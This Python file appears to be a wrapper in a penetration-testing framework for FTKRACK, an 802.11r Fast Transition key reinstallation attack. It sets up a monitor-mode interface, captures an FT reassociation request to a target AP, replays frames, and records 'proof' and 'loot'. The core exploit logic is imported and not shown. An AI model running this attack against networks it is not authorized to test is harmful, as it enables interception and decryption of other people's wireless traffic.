"""CINDER wrapper for FTKRACK (802.11r FT key reinstallation test)."""

from __future__ import annotations

import json
import os
import re
import subprocess
import sys
import time
from pathlib import Path

import cinder_api as api

HERE = Path(__file__).resolve().parent
if str(HERE) not in sys.path:
    sys.path.insert(0, str(HERE))

from ft import capture as ftcapture  # noqa: E402
from ft import inject  # noqa: E402
from ft.engine import Engine  # noqa: E402

MAC_RE = re.compile(r"^[0-9A-Fa-f]{2}(?::[0-9A-Fa-f]{2}){5}$")


def _args() -> dict:
    try:
        value = json.loads(os.environ.get("CINDER_ARGS", "{}"))
    except ValueError:
        return {}
    return value if isinstance(value, dict) else {}


def _run(argv: list[str], timeout: float = 20) -> subprocess.CompletedProcess:
    return subprocess.run(argv, capture_output=True, text=True, timeout=timeout,
                          errors="replace")


def _monitor_from_sysfs() -> str:
    base = Path("/sys/class/net")
    try:
        names = sorted(base.iterdir())
    except OSError:
        return ""
    for path in names:
        if path.name.endswith("mon") and inject.is_monitor(path.name):
            return path.name
    return ""


def _usb_candidates() -> list[str]:
    base = Path("/sys/class/net")
    out = []
    try:
        names = sorted(p.name for p in base.iterdir())
    except OSError:
        return out
    for name in names:
        if name.startswith("wlan") and name != "wlan0" and not name.endswith("mon"):
            out.append(name)
    return out


def _ensure_monitor(requested: str) -> tuple[str, str, str]:
    """Return (monitor, created_from, error)."""
    requested = requested.strip()
    if requested and requested.lower() != "auto":
        if inject.is_monitor(requested):
            return requested, "", ""
        return "", "", f"{requested} is not a radiotap monitor interface (ARPHRD 803)"
    found = inject.find_monitor()
    if found:
        return found, "", ""
    for base in _usb_candidates():
        api.log(f"+ starting monitor mode on {base}")
        try:
            proc = _run(["airmon-ng", "start", base], timeout=30)
        except (OSError, subprocess.TimeoutExpired) as exc:
            api.log(f"!airmon-ng: {exc}")
            continue
        for line in (proc.stdout + "\n" + proc.stderr).splitlines():
            if line.strip():
                api.log("  " + line.strip())
        found = _monitor_from_sysfs() or inject.find_monitor()
        if found:
            return found, base, ""
    return "", "", ("no monitor interface found. Plug the AWUS036ACS in, then run "
                    "airmon-ng start wlan1 (the internal wlan0 cannot monitor)")


def _emit(engine: Engine, seen: list[str]) -> None:
    logs = engine.state.get("logs") or []
    for line in logs[len(seen):]:
        api.log(line)
    seen[:] = logs


def main() -> int:
    args = _args()
    requested = str(args.get("iface", "auto")).strip() or "auto"
    bssid = str(args.get("bssid", "")).strip().lower()
    if not MAC_RE.match(bssid):
        api.log("!enter a valid AP BSSID")
        return 2
    try:
        seconds = int(str(args.get("seconds", "12")).strip())
        count = int(str(args.get("count", "3")).strip())
    except ValueError:
        api.log("!seconds and count must be whole numbers")
        return 2
    if not 1 <= seconds <= 120:
        api.log("!seconds must be 1-120")
        return 2
    if not 1 <= count <= 10:
        api.log("!count must be 1-10")
        return 2

    if api.dry_run():
        api.log(f"dry-run: would monitor {requested}, wait {seconds}s for an "
                f"802.11r FT request for {bssid}, replay {count} frame(s)")
        return 0

    mon, created_from, error = _ensure_monitor(requested)
    if not mon:
        api.log("!" + error)
        return 3
    api.log(f"+ monitor interface {mon}")

    data = api.data_dir()
    engine = Engine(state_path=str(data / "ftkrack-state.json"),
                    cmd_path=str(data / "ftkrack-cmd.jsonl"),
                    loot=str(data))
    seen: list[str] = []
    try:
        engine.handle({"cmd": "authorize"})
        engine.handle({"cmd": "iface", "value": mon})
        engine.handle({"cmd": "target", "value": bssid})
        engine.handle({"cmd": "monitor"})
        _emit(engine, seen)
        if engine.state.get("monitor") != "ok":
            api.log("!monitor could not be opened")
            return 3

        engine.handle({"cmd": "sniff", "seconds": seconds})
        deadline = time.monotonic() + seconds + 2.0
        while time.monotonic() < deadline:
            if engine.injector is not None:
                buf = engine.injector.recv_frame()
                if buf:
                    engine.feed(buf)
            if engine.capture.ft_request:
                break
            time.sleep(0.01)
        _emit(engine, seen)
        if not engine.capture.ft_request:
            api.log("!no valid 802.11r FT reassociation request captured")
            engine._save_loot()
            return 1

        req = engine.capture.ft_request
        api.log(f"+ FT request: AP={req.get('bssid')} STA={req.get('sta')} "
                f"SSID={req.get('ssid')!r} MDID={req.get('mdid')}")
        engine.handle({"cmd": "replay", "count": count})
        deadline = time.monotonic() + ftcapture.REPLAY_WINDOW_S + 1.0
        while time.monotonic() < deadline:
            if engine.injector is not None:
                buf = engine.injector.recv_frame()
                if buf:
                    engine.feed(buf)
            time.sleep(0.01)
        engine.handle({"cmd": "verify"})
        engine._refresh()
        _emit(engine, seen)
        engine.save()
        proof = engine.state.get("proof") or {}
        if proof.get("confirmed"):
            api.log("+ PROOF CONFIRMED: " + str(proof.get("detail", "")))
            code = 0
        else:
            api.log("!PROOF UNCONFIRMED: " + str(proof.get("detail", "")))
            code = 1
        api.log(f"# loot is in {data}")
        return code
    finally:
        try:
            if engine.injector is not None:
                engine.injector.close()
        except OSError:
            pass
        if created_from:
            try:
                _run(["airmon-ng", "stop", mon], timeout=25)
                _run(["ip", "link", "set", created_from, "up"], timeout=10)
                api.log(f"+ restored {created_from}")
            except (OSError, subprocess.TimeoutExpired):
                pass


if __name__ == "__main__":
    raise SystemExit(main())
